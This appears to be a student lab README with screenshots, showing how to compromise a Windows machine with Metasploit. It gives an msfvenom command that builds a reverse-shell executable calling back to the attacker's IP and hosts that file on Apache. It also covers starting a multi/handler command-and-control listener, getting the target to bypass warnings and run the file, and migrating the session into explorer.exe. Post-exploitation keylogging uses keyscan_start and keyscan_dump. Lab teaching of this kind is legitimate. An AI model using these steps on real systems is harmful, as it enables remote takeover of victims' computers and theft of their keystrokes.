<img width="1197" height="255" alt="Screenshot 2026-12-04 234126" src="https://github.com/user-attachments/assets/ec8ef06f-c9b6-4a95-8cec-905e5d9c51f6" /><img width="826" height="592" alt="Screenshot 2026-12-04 231924" src="https://github.com/user-attachments/assets/e4f1d99d-fc32-49f4-8663-c9c9ad757dc7" /># Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:
<img width="815" height="345" alt="Screenshot 2026-12-04 231749" src="https://github.com/user-attachments/assets/c3926446-2cc6-4b20-804d-2e98b0bbaaf9" />



Create a malicious executable file fun.exe using msfvenom command
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.2 -f exe > fun.exe
## OUTPUT:
<img width="802" height="116" alt="Screenshot 2026-12-04 231810" src="https://github.com/user-attachments/assets/d8b15069-c14b-47d1-8f1f-2ca624a6c8e2" />


copy the fun.exe into the apache /var/www/html folder
## OUTPUT:

<img width="802" height="116" alt="Screenshot 2026-12-04 231810" src="https://github.com/user-attachments/assets/d8b15069-c14b-47d1-8f1f-2ca624a6c8e2" />


Start apache server
sudo systemctl apache2 start
## OUTPUT:
<img width="690" height="107" alt="Screenshot 2026-12-04 231853" src="https://github.com/user-attachments/assets/9441e4dd-7c2f-4514-ae53-42b26899c30c" /># 


Check the status of apache2
## OUTPUT:
<img width="1097" height="585" alt="Screenshot 2026-12-04 231909" src="https://github.com/user-attachments/assets/fed9957f-4a23-4556-9b86-b46363156feb" />



Invoke msfconsole:
## OUTPUT:


<img width="805" height="522" alt="Screenshot 2026-12-04 231950" src="https://github.com/user-attachments/assets/8c8793eb-9122-4cff-a881-860ee1065d07" />


Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:

<img width="1028" height="838" alt="Screenshot 2026-12-04 232819" src="https://github.com/user-attachments/assets/c0181404-a54a-4bc0-a07b-fe6f3da5059c" />


Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:


<img width="872" height="808" alt="Screenshot 2026-12-04 232834" src="https://github.com/user-attachments/assets/112aac88-3305-46f8-a704-2cdf985f3ed4" />


On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 
## OUTPUT:



Bypass any warning boxes, double-click the file, and allow it to run.
## OUTPUT:



On kali/parrot give the command exploit
## OUTPUT:

<img width="548" height="126" alt="Screenshot 2026-12-04 232842" src="https://github.com/user-attachments/assets/328d3207-7563-403f-b948-5990a446d2e9" />


To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:
<img width="486" height="145" alt="Screenshot 2026-12-04 232858" src="https://github.com/user-attachments/assets/364404d4-26a5-4e85-a4bc-0a2d6c11da11" />



The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:
<img width="800" height="503" alt="Screenshot 2026-12-04 232913" src="https://github.com/user-attachments/assets/0eb33453-a48a-4a19-b8c3-9faffe218f81" />


at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 
## OUTPUT:



Post Exploitation
The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:

<img width="502" height="51" alt="Screenshot 2026-12-08 090114" src="https://github.com/user-attachments/assets/a561e8c2-c667-44de-94c6-b952494e10f1" />



keyscan_dump	Shows the keystrokes captured so far
## OUTPUT:

<img width="1197" height="255" alt="Screenshot 2026-12-04 234126" src="https://github.com/user-attachments/assets/40594cb4-5141-4cc4-aed8-dd6742674232" />


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.
